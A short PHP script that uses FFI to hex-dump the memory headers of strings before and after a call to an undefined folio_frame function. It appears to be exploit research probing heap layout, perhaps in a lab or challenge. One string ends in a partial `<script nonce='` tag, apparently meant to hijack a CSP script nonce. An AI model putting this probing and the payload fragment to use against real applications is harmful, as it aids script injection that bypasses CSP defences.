<?php
$ffi=FFI::cdef("uintptr_t ptr_const(const char* s);", __DIR__."/libptr.so");
function addr($s){global $ffi; return intval($ffi->ptr_const($s));}
function dump_hdr($name,$s){$p=addr($s); printf("%s len=%d val=0x%x hdr=0x%x\n",$name,strlen($s),$p,$p-24); $mem=FFI::cast("uint8_t*", $p-24); for($i=0;$i<64;$i++){printf("%02x", $mem[$i]); if($i%8==7) echo " ";} echo "\n";}
$name=str_repeat("N",64); $memo=str_repeat("M",64); $reserve=str_repeat("R",255); $nonce=bin2hex(random_bytes(16)); $carry=str_repeat("C",39)."<script nonce='";
dump_hdr('input name',$name); dump_hdr('input memo',$memo); dump_hdr('reserve',$reserve); dump_hdr('nonce',$nonce); dump_hdr('carry',$carry);
$frame=folio_frame($name,$memo,$reserve);
dump_hdr('frame name',$frame['name']); dump_hdr('frame memo',$frame['memo']); dump_hdr('frame reserve',$frame['reserve']); dump_hdr('nonce after',$nonce);
?>
